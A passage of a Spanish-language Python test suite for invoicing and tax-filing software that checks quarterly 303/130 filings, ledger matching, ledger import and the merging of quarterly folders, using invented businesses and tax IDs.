    for fila in (["Fecha contabilizado", "Fecha documento", "Nú FRA.", "NIF/CIF", "Base", "Cuota"], *filas):
        wb.active.append(fila)
    wb.save(f)
    return f


def aprobada(b, nombre, numero, fecha, total=1100):
    d = {**BUENA, "numero_factura": numero, "fecha": fecha, "iva": [{"tipo": 10, "base": round(total / 1.1, 2), "cuota": round(total - total / 1.1, 2)}], "total": total}
    i = meter(b, nombre, d)
    b.decidir(i, "aprobada", d)
    return i


@pytest.mark.parametrize("orden", [(2026, 2025), (2025, 2026)])
def test_una_factura_de_diciembre_registrada_en_enero_no_cuenta_en_los_dos_años(b, junio, orden):
    """Con los trimestres de dos años dados por presentados, la factura de diciembre que el otro programa registró en enero quedaba
    en el 4T de un año (por su fecha) y en el 1T del siguiente (por el libro): su gasto y su IVA contaban en los dos años."""
    from facturas.cuentas import preparar
    from facturas.presentados import incluidas, marcar

    i = aprobada(b, "diciembre", "DIC-1", "2025-12-20")
    marcar(b, [justificante(m, a, t) for m in ("303", "130") for a, t in ((2025, 4), (2026, 1))])
    assert b.cierres[2025][4]["facturas"] == [i] and b.cierres[2026][1]["facturas"] == []
    libros = {2026: libro_de_otro(b.carpeta.parent / "libro2026.xlsx", ["08/01/2026", "20/12/2025", "DIC-1", "B12345674", 1000, 100]),
              2025: libro_de_otro(b.carpeta.parent / "libro2025.xlsx", ["15/11/2025", "15/11/2025", "OTRA", "B12345674", 10, 1])}
    resumen = {año: incluidas(b, libros[año], año)[0] for año in orden}
    assert resumen[2026][1]["entran"] == [i] and resumen[2026][1]["de_otros"] == [i] and resumen[2026][1]["ya_presentadas"] == []
    assert b.cierres[2025][4]["facturas"] == [] and b.cierres[2026][1]["facturas"] == [i]
    de_ella = {año: [(x["t"], x["gasto"], x["deducible"]) for x in preparar(b, año, 4)["gastos"] if x.get("id") == i] for año in (2025, 2026)}
    assert de_ella == {2025: [], 2026: [(1, 1000.0, 100.0)]}


def test_lo_presentado_con_este_programa_no_se_mueve_por_el_libro_de_otro(b, junio):
    """La misma factura en un trimestre presentado con este programa y, por el libro del otro, en uno del año siguiente: se queda
    donde se presentó aquí, no entra en el otro y se dice (antes quedaba en los dos)."""
    from facturas.cuentas import presentar
    from facturas.presentados import incluidas, marcar

    i = aprobada(b, "diciembre", "DIC-1", "2025-12-20")
    presentar(b, 2025, 4)
    marcar(b, [justificante(m, 2026, 1) for m in ("303", "130")])
    resumen, _ = incluidas(b, libro_de_otro(b.carpeta.parent / "libro.xlsx", ["08/01/2026", "20/12/2025", "DIC-1", "B12345674", 1000, 100]), 2026)
    assert resumen[1]["ya_presentadas"] == [i] and resumen[1]["entran"] == [] and resumen[1]["de_otros"] == [] and resumen[1]["abiertas"] == []
    assert b.cierres[2025][4]["facturas"] == [i] and b.cierres[2026][1]["facturas"] == []


def test_el_numero_del_libro_no_se_lleva_la_factura_que_solo_acaba_igual():
    """La fila «2026/11» del libro del otro programa se llevaba la factura «1» del mismo proveedor (su número es el final del otro,
    letra a letra) y la «11» se quedaba sin fila: la «1» pasaba al trimestre de la «11». Y el mismo número en una factura de otro año
    y otro importe (quien numera desde 1 cada año) no es la misma."""
    from facturas.presentados import _casar

    def factura(i, numero, fecha, total):
        return {"id": i, "datos": {"nif_emisor": "B12345674", "numero_factura": numero, "fecha": fecha, "total": total}}

    def fila(numero, registro, documento, total):
        return {"nif": "B12345674", "numero": numero, "registro": registro, "documento": documento, "total": total}

    facturas = [factura("la-1", "1", "2026-06-20", 121), factura("la-11", "11", "2026-09-20", 242)]
    libro = [fila("2026/11", "2026-09-25", "2026-09-20", 242.0), fila("2026/1", "2026-06-25", "2026-06-20", 121.0)]
    assert {i: x["numero"] for i, x in _casar(libro, facturas).items()} == {"la-11": "2026/11", "la-1": "2026/1"}
    assert {i: x["numero"] for i, x in _casar(libro[::-1], facturas[::-1]).items()} == {"la-11": "2026/11", "la-1": "2026/1"}
    # con la serie delante, como siempre; y si dos acaban igual, por la fecha y el total
    series = [factura("a", "A-00077", "2026-03-01", 50), factura("b", "B-00077", "2026-03-02", 60)]
    assert {i: x["numero"] for i, x in _casar([fila("2026-00077", "2026-03-05", "2026-03-02", 60.0)], series).items()} == {"b": "2026-00077"}
    assert _casar([fila("2026-00077", "2026-03-05", "2026-03-09", 70.0)], series) == {}
    assert {i: x["numero"] for i, x in _casar([fila("FRA B-00077", "2026-03-05", "", 0.0)], series).items()} == {"b": "FRA B-00077"}
    # el «1» de 2025 no es el «1» de 2026 (otro día y otro importe); el de 2026, sí, aunque el de 2025 esté antes
    dos_años = [factura("de-2025", "1", "2025-02-07", 300), factura("de-2026", "1", "2026-02-08", 500)]
    assert _casar([fila("1", "2026-02-10", "2026-02-08", 500.0)], dos_años[:1]) == {}
    assert list(_casar([fila("1", "2026-02-10", "2026-02-08", 500.0)], dos_años)) == ["de-2026"]
    assert list(_casar([fila("1", "2026-02-10", "", 0.0)], dos_años)) == ["de-2026"]  # sin fecha del documento en el libro: la más cercana


def test_el_modelo_sin_justificante_no_se_guarda_como_presentado_con_lo_de_ese_momento(b, junio):
    """Con el justificante de un solo modelo, el otro se guardaba como presentado con lo que el programa calculara en ese momento: con
    la carpeta recién empezada, ceros, y de ahí salía para siempre «lo pagado antes» (casilla 05) de los 130 siguientes."""
    from facturas.cuentas import preparar
    from facturas.presentados import NoSeEntiende, marcar
    from facturas.renta import _pagos

    assert marcar(b, [justificante("303", 2026, 1, "500,00")]) == [(2026, 1, ["303"])]
    assert b.cierres[2026][1]["130"] == {} and b.cierres[2026][1]["303"]["46"] == 500
    h = b.hoja(2026)
    h["ingresos"]["1"] = [{"fecha": "2026-02-28", "numero": "", "hasta": "", "nif": "", "nombre": "Caja", "base": "20000", "tipo": "10", "cuota": "2000", "retencion": ""}]
    b.guardar_hoja(2026, h | {"version": h["version"] + 1})
    p = preparar(b, 2026, 2)
    del_1t, del_2t = p["modelos"][0][1], p["modelos"][1][1]
    assert del_1t["19"] > 0 and del_2t["05"] == del_1t["19"]  # lo pagado antes es lo que sale ahora del 1T, no cero
    assert not any("130 del 1T," in x for _, x in p["avisos"]) and any("303 del 1T, 500,00 € presentado y 2.000,00 € aquí" in x for _, x in p["avisos"])
    assert any("No está el justificante del 130 del 1T de 2026" in x and "resta 3.800,00 €, lo que sale aquí para él" in x for _, x in p["avisos"])
    assert _pagos(p)[1] == "los del 1T y 2T son los que salen aquí, porque no constan como presentados"  # y la renta lo dice
    # el justificante que faltaba se puede pasar después: completa el trimestre, y lo que ya tenía el suyo no se pisa
    assert marcar(b, [justificante("130", 2026, 1, "700,00")]) == [(2026, 1, ["130", "303"])]
    assert b.cierres[2026][1]["130"]["19"] == 700 and b.cierres[2026][1]["303"]["46"] == 500
    assert b.cierres[2026][1]["justificantes"] == {"303": "3030000000001", "130": "1300000000001"}
    assert preparar(b, 2026, 2)["modelos"][1][1]["05"] == 700
    for m in ("303", "130"):
        with pytest.raises(NoSeEntiende, match="ya está marcado"):
            marcar(b, [justificante(m, 2026, 1, "1,00")])


# --- 15. El libro de Hacienda, que es el que saca este mismo programa, no se entendía al importar ---


def test_los_libros_que_saca_el_programa_se_pueden_importar(b, junio):
    """«gastos» no leía ninguna línea del libro de gastos de este programa (sin decir nada: miraba la primera hoja, la de ingresos), y
    «tipos» e «incluidas» no encontraban las columnas (los títulos van en dos filas y el número es «(Serie-Número)»)."""
    from facturas.cuentas import ficheros
    from facturas.importar import leer_gastos, leer_libro, leer_tipos
    from facturas.presentados import NoSeEntiende, leer_recibidas

    aprobada(b, "enero", "F-1", "2026-01-20")
    aprobada(b, "febrero", "F-2", "2026-02-20", 220)
    b.guardar_hoja(2026, {"version": 1, "ingresos": {"1": [{"fecha": "2026-01-31", "numero": "", "hasta": "", "nif": "", "nombre": "Caja", "base": "5000", "tipo": "10",
                                                              "cuota": "500", "retencion": ""}]},
                          "otros": {"1": [{"fecha": "2026-01-31", "concepto": "G05", "nombre": "Seguridad Social", "importe": "290,55", "nif": "", "retencion": ""}]},
                          "tratos": {"B12345674": {"concepto": "G01", "iva": "", "gasto": "", "base": ""}}, "datos": {"epigrafe": "673.2"}})
    _, hechos = ficheros(b, 2026, 1)
    iva, irpf = sorted(f for f in hechos if f.name.startswith("2026"))
    recibidas = leer_recibidas(iva)
    assert sorted((x["nif"], x["numero"], x["documento"], x["total"]) for x in recibidas) == [("B12345674", "F-1", "2026-01-20", 1100.0), ("B12345674", "F-2", "2026-02-20", 220.0)]
    por, malas, sin_tipo, _ = leer_gastos(irpf)
    assert malas == [] and sin_tipo == [] and [(x["nombre"], x["importe"]) for x in por[2026, 1]] == [("Seguridad Social", "290,55")]
    assert list(leer_tipos(irpf)) == ["B12345674"]
    ventas, malas = leer_libro(irpf)
    assert malas == [] and [x["base"] for x in ventas[2026, 1]] == ["5000,00"]
    with pytest.raises(NoSeEntiende, match="libro de facturas recibidas del IVA"):  # el de gastos no lleva la fecha: antes, «ninguna está en el libro»
        leer_recibidas(irpf)


# --- 16. Apartar y recuperar una factura perdía lo que había corregido una persona ---


def test_apartar_y_recuperar_no_pierde_lo_corregido(b, junio):
    """Leída sin avisos, corregida y aprobada; apartada por error y recuperada: pasaba sola, con la fecha y el IVA de la lectura."""
    corregida = {**BUENA, "fecha": "2026-01-03", "iva": [{"tipo": 21, "base": 909.09, "cuota": 190.91}]}
    i = meter(b, "factura")
    assert estados(b) == {"factura.pdf": ("sola", [])}
    b.decidir(i, "aprobada", corregida)
    b.decidir(i, "apartada")
    assert b.decidir(i, "revisar") == []
    (x,) = b.todas()
    assert (x["estado"], [m["texto"] for m in x["motivos"]]) == ("revisar", ["la habías apartado: mira que esté bien y apruébala"])
    assert x["datos"] == corregida
    b.repasar()  # y ahí se queda, con cualquier otra decisión
    assert b.todas()[0]["datos"] == corregida and b.todas()[0]["estado"] == "revisar"
    b.decidir(i, "aprobada", {**corregida, "numero_factura": "F-0013"})
    b.decidir(i, "apartada")
    b.decidir(i, "revisar")
    assert b.todas()[0]["datos"]["numero_factura"] == "F-0013"


def test_la_que_se_aparto_sin_aprobar_vuelve_con_su_lectura_y_sus_motivos(b, junio):
    """«Vuelve a estar por revisar.», decía la pantalla, y la que no tenía nada que decir pasaba sola en cuanto se recuperaba."""
    i = meter(b, "factura")
    j = meter(b, "descuadrada", {**BUENA, "numero_factura": "F-0099", "total": 1200}, TEXTO.replace("F-0012", "F-0099"))
    antes = estados(b)["descuadrada.pdf"][1]
    assert antes
    for k in (i, j):
        b.decidir(k, "apartada")
        b.decidir(k, "revisar")
    assert estados(b) == {"factura.pdf": ("revisar", ["la habías apartado: mira que esté bien y apruébala"]),
                          "descuadrada.pdf": ("revisar", ["la habías apartado: mira que esté bien y apruébala", *antes])}


def test_volver_a_leer_no_borra_lo_que_una_persona_copio_a_mano(b, junio):
    """«Volver a leer…» olvida las que no se pudieron leer; la que una persona había copiado a mano, apartado y recuperado, también."""
    (b.carpeta / "borrosa.pdf").write_bytes(pdf([(50, 700, 12, "Factura borrosa")]))
    (b.carpeta / "otra.pdf").write_bytes(pdf([(50, 700, 12, "Otra factura borrosa")]))
    for clave, f in list(b.nuevas()):
        b.guardar(clave, f, "", {"leido": None, "contraste": None, "visto": False, "escaneo": True, "coste": 0})
    i = next(x["id"] for x in b.todas() if x["fichero"] == "borrosa.pdf")
    b.decidir(i, "aprobada", BUENA)
    b.decidir(i, "apartada")
    b.decidir(i, "revisar")
    assert b.releer() == 1 and [(x["fichero"], x["datos"]["total"]) for x in b.todas()] == [("borrosa.pdf", 1100)]


# --- 11. «juntar» perdía sin decirlo casi todo lo que no eran facturas ni apuntes ---


def _otra(tmp_path, nombre):
    return bandeja(tmp_path / nombre)


def test_juntar_lleva_todo_lo_de_cada_año(tmp_path):
    """De la hoja del año solo pasaban los ingresos, los gastos sin factura, los tipos y los datos: se perdían los módulos, la renta, la
    apertura, los asientos de ajuste, los cobros, la memoria y los 303 mensuales presentados, sin avisar."""
    from facturas.juntar import juntar

    una, dos = _otra(tmp_path, "1T"), _otra(tmp_path, "2T")
    linea = {"fecha": "2026-01-31", "nombre": "Caja de enero", "base": "1000,00", "tipo": "10", "cuota": "100,00"}
    una.guardar_hoja(2026, {"version": 4, "ingresos": {"1": [linea]}, "otros": {}, "tratos": {"B12345674": {"concepto": "", "iva": "", "gasto": "", "base": ""}},
                            "datos": {"epigrafe": "673.2"}, "modulos": {"mesas": "8", "enero": {"Mesas": "8"}}, "renta": {"comunidad": "09"},
                            "apertura": [{"cuenta": "572", "debe": "3000", "haber": ""}], "ajustes": [{"id": "a", "cuenta": "694", "debe": "50"}],
                            "caja": {"emitida:F2026-00001": "10/02/2026"}, "memoria_final": [["1. Actividad", "Un bar."]], "memoria_borrador": [["1. Actividad", "Borrador."]],
                            "deposito": {"cnae": "5630"}, "lo_que_venga": {"x": "1"}})
    dos.guardar_hoja(2026, {"version": 2, "ingresos": {"2": [{**linea, "fecha": "2026-04-30"}]}, "otros": {}, "tratos": {"B12345674": {"concepto": "G01", "iva": "", "gasto": "", "base": ""}},
                            "datos": {"epigrafe": ""}, "modulos": {"mesas": "9", "enero": {"Mesas": "8", "Barra": "4"}}, "renta": {"comunidad": "", "nacimiento": "1980-01-01"},
                            "apertura": [{"cuenta": "572", "debe": "1", "haber": ""}], "ajustes": [{"id": "b", "cuenta": "694", "debe": "50"}, {"id": "c", "cuenta": "681", "debe": "7"}],
                            "caja": {"emitida:F2026-00002": "10/05/2026"}})
    una.meses_303 = {2026: {"01": {"lineas": [], "303": {"71": 10.0}}}}
    dos.meses_303 = {2026: {"01": {"lineas": [], "303": {"71": 99.0}}, "04": {"lineas": [], "303": {"71": 20.0}}}}
    una.bienes = {"version": 1, "lista": [{"id": "x", "nombre": "Cafetera", "fecha": "2026-01-02", "valor": "900"}]}
    dos.bienes = {"version": 1, "lista": [{"id": "x", "nombre": "Cafetera", "fecha": "2026-01-02", "valor": "900", "baja": "2026-05-01"}]}
    una.terceros = {"version": 1, "provincias": {}, "declarante": {"nombre": "", "telefono": ""}, "locales": {}}
    dos.terceros = {"version": 1, "provincias": {"B12345674": "17"}, "declarante": {"nombre": "BAR INVENTADO", "telefono": "600000000"}, "locales": {}}
    r = juntar(tmp_path / "año", [una.carpeta, dos.carpeta])
    n = Bandeja(tmp_path / "año")
    h = n.hoja(2026)
    assert sorted(h["ingresos"]) == ["1", "2"] and h["tratos"]["B12345674"]["concepto"] == "G01" and h["datos"]["epigrafe"] == "673.2" and h["version"] == 4
    assert h["modulos"] == {"mesas": "8", "enero": {"Mesas": "8", "Barra": "4"}} and h["renta"] == {"comunidad": "09", "nacimiento": "1980-01-01"}
    assert h["apertura"] == [{"cuenta": "572", "debe": "3000", "haber": ""}] and [x["id"] for x in h["ajustes"]] == ["a", "c"]
    assert h["caja"] == {"emitida:F2026-00001": "10/02/2026", "emitida:F2026-00002": "10/05/2026"} and h["deposito"] == {"cnae": "5630"}
    assert h["memoria_final"] == [["1. Actividad", "Un bar."]] and h["memoria_borrador"] == [["1. Actividad", "Borrador."]] and h["lo_que_venga"] == {"x": "1"}
    assert n.meses_303 == {2026: {"01": {"lineas": [], "303": {"71": 10.0}}, "04": {"lineas": [], "303": {"71": 20.0}}}}
    assert n.terceros["declarante"] == {"nombre": "BAR INVENTADO", "telefono": "600000000"} and n.terceros["provincias"] == {"B12345674": "17"}
    for trozo in ("Lo escrito en «Módulos» de 2026 no es igual en 2T (1 casilla)", "La apertura de la contabilidad de 2026 no es igual en 2T",
                  "Los asientos de ajuste de 2026 están escritos en más de una carpeta", "El 303 del mes 01 de 2026 está marcado", "El bien «Cafetera» no está igual en 2T"):
        assert sum(trozo in x for x in r["avisos"]) == 1, (trozo, r["avisos"])
    assert not any("Renta" in x or "Cobros" in x for x in r["avisos"])  # lo que no se contradice no se dice


def test_juntar_lleva_presupuestos_almacen_y_lo_que_hay_sin_leer(tmp_path):
    """Los presupuestos, lo que se factura cada mes, el almacén, lo mandado al SII y lo que estaba sin leer se quedaban en la carpeta vieja."""
    from facturas import almacen, sii
    from facturas.emitir import Emision
    from facturas.juntar import juntar
    from facturas.presupuestos import Presupuestos

    una, dos = _otra(tmp_path, "1T"), _otra(tmp_path, "2T")
    Emision(una).ajustes = {"direccion": "Calle Inventada 1, 17190 Salt"}
    for x in (una, dos):
        Presupuestos(x).crear({"tipo": "F1", "cliente": {"nombre": "Empresa Inventada SL", "nif": "B12345674", "direccion": "Calle Ficticia 2, 28001 Madrid"},
                               "lineas": [{"concepto": "Reforma", "precio": "1000", "tipo": 21}]})
    with una._db() as db:
        almacen.preparar_db(db)
        db.execute("INSERT INTO almacen_articulos (codigo, nombre, precio, iva, minimo, stock, activo) VALUES ('CAFE', 'Café', 2, '10', 0, 1, 1)")
    for x, cuando in ((dos, "2026-02-01T10:00:00"), (una, "2026-03-01T10:00:00")):
        with x._db() as db:
            sii.preparar_db(db)
            db.execute("INSERT INTO sii (cuando, libro, accion, nif, numero) VALUES (?, 'emitidas', 'alta', 'B12345674', ?)", (cuando, x.carpeta.name))
    meter(una, "leida")
    (dos.carpeta / "leida.pdf").write_bytes((una.carpeta / "leida.pdf").read_bytes())  # la misma, sin leer en la segunda: ya está leída
    (dos.carpeta / "sin leer.pdf").write_bytes(pdf([(50, 700, 12, "Sin leer")]))
    (dos.carpeta / "notas.txt").write_text("cosas")
    dos._escribir("portal.json", {"enlace": {"huella": "0" * 64}, "peticiones": [], "subidas": []})
    r = juntar(tmp_path / "año", [una.carpeta, dos.carpeta])
    n = Bandeja(tmp_path / "año")
    assert (r["facturas"], r["sin_leer"], r["renombradas"]) == (1, 1, []) and [f.name for _, f in n.nuevas()] == ["sin leer.pdf"]
    assert len(Presupuestos(n).todos()) == 1 and Emision(n).ajustes["direccion"] == "Calle Inventada 1, 17190 Salt"
    assert Emision(n).ajustes["instalacion"] != Emision(una).ajustes["instalacion"]
    with n._db() as db:
        assert [x["codigo"] for x in db.execute("SELECT codigo FROM almacen_articulos")] == ["CAFE"]
        assert [x["numero"] for x in db.execute("SELECT numero FROM sii ORDER BY n")] == ["2T", "1T"]  # por orden de envío, que el último es el que vale
        with pytest.raises(sqlite3.DatabaseError, match="no se borra"):
            db.execute("DELETE FROM sii")
    for trozo in ("Hay presupuestos o facturas que se repiten en más de una carpeta y no se pueden juntar: pasa lo de 1T; lo de 2T, no.",
                  "El portal del cliente de 2T", "En 2T hay además «notas.txt»: no se copia."):
        assert sum(trozo in x for x in r["avisos"]) == 1, (trozo, r["avisos"])


def test_juntar_avisa_de_la_misma_factura_aprobada_en_las_dos(tmp_path):
    """Dos escaneos de la misma factura, aprobado cada uno en su carpeta: contaba dos veces y no se decía."""
    from facturas.juntar import juntar

    una, dos = _otra(tmp_path, "1T"), _otra(tmp_path, "2T")
    una.decidir(meter(una, "pan"), "aprobada", BUENA)
    dos.decidir(meter(dos, "pan (otra copia)"), "aprobada", BUENA)
    dos.decidir(meter(dos, "queso", {**BUENA, "numero_factura": "F-0050", "total": 50}), "aprobada", {**BUENA, "numero_factura": "F-0050", "total": 50})
    r = juntar(tmp_path / "año", [una.carpeta, dos.carpeta])
    assert [x for x in r["avisos"] if "aprobadas las dos" in x] == [
        "«pan (otra copia).pdf» (de 2T) y «pan.pdf» (de 1T) parecen la misma factura y están aprobadas las dos: contaría dos veces. Aparta una."]


def test_juntar_un_fichero_con_dos_facturas_y_los_nombres_repetidos(tmp_path):
    """Un Facturae con dos facturas se copiaba dos veces, con dos nombres. Y al cambiar de nombre un XML, su PDF dejaba de ser su copia."""
    from facturas.ejemplo import LUZ
    from facturas.juntar import juntar

    una, dos = _otra(tmp_path, "1T"), _otra(tmp_path, "2T")
    suelta = LUZ[LUZ.index("<Invoice>"):LUZ.index("</Invoices>")]
    (una.carpeta / "luz.xml").write_text(LUZ)
    (dos.carpeta / "LUZ.xml").write_text(LUZ.replace("<InvoiceNumber>77", "<InvoiceNumber>80").replace("</Invoices>", suelta.replace(">77<", ">81<") + "</Invoices>"))
    (dos.carpeta / "LUZ.pdf").write_bytes(pdf([]))  # el PDF de la electrónica, que no hace falta leer
    for x in (una, dos):
        x.meter_electronicas()
        assert list(x.nuevas()) == []
    r = juntar(tmp_path / "año", [una.carpeta, dos.carpeta])
    n = Bandeja(tmp_path / "año")
    assert sorted(f.name for f in n.carpeta.iterdir() if f.is_file()) == ["LUZ (2).pdf", "LUZ (2).xml", "luz.xml"]
    assert sorted((x["fichero"], x["datos"]["numero_factura"]) for x in n.todas()) == [("LUZ (2).xml", "L26-80"), ("LUZ (2).xml", "L26-81"), ("luz.xml", "L26-77")]
    assert r["sin_leer"] == 0


def test_juntar_el_banco_en_dos_formatos_y_lo_que_no_se_sabe(tmp_path):
    """El mismo mes del banco en Norma 43 en una carpeta y en Excel en la otra (con otro texto): los movimientos entraban dos veces."""
    from facturas.banco import Banco
    from facturas.juntar import juntar

    una, dos = _otra(tmp_path, "1T"), _otra(tmp_path, "2T")
    cuenta = "ES9121000418450200051332"
    for x, texto, decision in ((una, "RECIBO EJEMPLO", None), (dos, "ADEUDO EJEMPLO SL", json.dumps({"no_lleva": True, "gasto": "G24"}))):
        Banco(x)
        with x._db() as db:
            db.execute("INSERT INTO extractos (fichero, cuenta, desde, hasta) VALUES (?, ?, '2026-02-01', '2026-02-28')", (f"{x.carpeta.name}.n43", cuenta))
            db.execute("INSERT INTO extractos (fichero, cuenta, desde, hasta) VALUES ('suelto.csv', '', '2026-02-01', '2026-02-28')")
            db.executemany("INSERT INTO movimientos (extracto, cuenta, fecha, texto, importe, decision, saldo) VALUES (?,?,?,?,?,?,?)",
                           [(1, cuenta, "2026-02-05", texto, -110.0, decision, 900.0), (1, cuenta, "2026-02-05", "COMISION", -110.0, None, 790.0),
                            (2, "", "2026-02-09", texto, -7.0, None, None)])
    r = juntar(tmp_path / "año", [una.carpeta, dos.carpeta])
    n = Bandeja(tmp_path / "año")
    with n._db() as db:
        filas = [tuple(x) for x in db.execute("SELECT cuenta, texto, importe, decision IS NOT NULL FROM movimientos ORDER BY id")]
    # los dos de la cuenta conocida, una vez (y lo decidido, en el suyo); el de la cuenta que no se sabe, dos, y se avisa
    assert filas == [(cuenta, "RECIBO EJEMPLO", -110.0, 1), (cuenta, "COMISION", -110.0, 0), ("", "RECIBO EJEMPLO", -7.0, 0), ("", "ADEUDO EJEMPLO SL", -7.0, 0)]
    assert r["movimientos"] == 4 and [x for x in r["avisos"] if "movimiento" in x] == [
        "Un movimiento del banco de 2T coincide en día e importe con otros de otra carpeta, y sus extractos no dicen de qué cuenta son: mira en «Banco» que no estén dos veces."]
    Banco(n).quitar(1)  # el extracto de la primera: lo que también traía el de la segunda se queda
    with n._db() as db:
        assert db.execute("SELECT COUNT(*) FROM movimientos WHERE cuenta = ?", (cuenta,)).fetchone()[0] == 2


def test_juntar_encuentra_el_documento_con_otro_nombre(tmp_path):
    """Con el nombre cambiado, la factura se juntaba «sin él» y el documento se quedaba en la carpeta vieja: ni como suyo ni por leer."""
    from facturas.juntar import juntar

    una, dos = bandeja(tmp_path / "a"), bandeja(tmp_path / "b")
    i = meter(una, "luz")
    (una.carpeta / "luz.pdf").rename(una.carpeta / "Luz enero.pdf")
    crudo = (una.carpeta / "Luz enero.pdf").read_bytes()
    r = juntar(tmp_path / "año", [una.carpeta, dos.carpeta])
    nueva = Bandeja(tmp_path / "año")
    assert r["avisos"] == [] and nueva.fichero(i).read_bytes() == crudo and list(nueva.nuevas()) == []


def test_juntar_sin_saber_de_quien_son_y_a_medias(tmp_path, monkeypatch):
    """Sin el nombre ni el NIF en ninguna carpeta acababa en un fallo sin explicar (`StopIteration`) y con la carpeta nueva a medio hacer."""
    from facturas import juntar as modulo

    una, dos = Bandeja(_vacia(tmp_path / "a")), Bandeja(_vacia(tmp_path / "b"))
    r = modulo.juntar(tmp_path / "año", [una.carpeta, dos.carpeta])
    assert r["avisos"] == ["«a» y «b» no dicen de quién son (sin NIF): mira que todas las carpetas sean del mismo negocio, y ponle el nombre y el NIF a la nueva en «Inicio», en «El negocio»."]
    una.negocio = {"nombre": "Bar", "nif": "00000001-R"}
    dos.negocio = {"nombre": "Bar", "nif": "00000001R"}  # el mismo NIF, escrito de otra manera
    assert modulo.juntar(tmp_path / "otro", [una.carpeta, dos.carpeta])["avisos"] == []
    monkeypatch.setattr(modulo, "_banco", lambda *x: 1 / 0)
    (tmp_path / "hecha").mkdir()
    for destino in ("hecha", "por hacer"):
        with pytest.raises(ZeroDivisionError):
            modulo.juntar(tmp_path / destino, [una.carpeta, dos.carpeta])
    assert list((tmp_path / "hecha").iterdir()) == [] and not (tmp_path / "por hacer").exists()
    monkeypatch.undo()
    (dos.datos / "bienes.json").write_text('{"lista": [')
    with pytest.raises(modulo.NoSePuede, match="«b» están estropeados: no se puede leer «bienes.json»"):
        modulo.juntar(tmp_path / "n", [una.carpeta, dos.carpeta])
    with pytest.raises(modulo.NoSePuede, match="al menos dos carpetas"):
        modulo.juntar(tmp_path / "n", [una.carpeta, una.carpeta])


def test_en_una_sociedad_no_se_pierde_el_aviso_que_lleva_un_130_en_el_numero(tmp_path):
    """Una sociedad no presenta el 130, y se quitaban todos los avisos con «130» en cualquier sitio: también los de la factura V-1301 o los de
    un importe de 1.130 €. Ahora los del 130 no se hacen, y los demás salen todos."""
    from facturas.cuentas import preparar, presentar

    x = bandeja(tmp_path / "a")
    linea = {"fecha": "2026-02-01", "numero": "V-1301", "hasta": "", "nif": "B00210005", "nombre": "Cliente Inventado SL", "base": "1130", "tipo": "21", "cuota": "", "retencion": ""}
    x.guardar_hoja(2026, x.hoja(2026) | {"datos": {"forma": "sociedad", "epigrafe": "501.1", "capital": "3000", "constitucion": "2020-01-01"}, "ingresos": {"1": [linea, linea]}})
    presentar(x, 2026, 1)
    x.guardar_hoja(2026, x.hoja(2026) | {"ingresos": {"1": [linea, linea, linea]}})
    textos = [t for _, t in preparar(x, 2026, 1)["avisos"]]
    assert "El ingreso V-1301 está apuntado 3 veces al 21 %." in textos
    assert any(t.startswith("El 303 del 1.º trimestre ya se presentó") for t in textos) and not any("El 130" in t or "difícil justificación" in t or "beneficio del año anterior" in t for t in textos)
    assert [t for t in textos if "130" in t.replace("V-1301", "").replace("1.130", "")] == [
        "Sociedad: no hay 130. Los pagos fraccionados (202) y el Impuesto sobre Sociedades del año (200) salen en «Contabilidad»."]


def _vacia(c):
    c.mkdir()
    return c
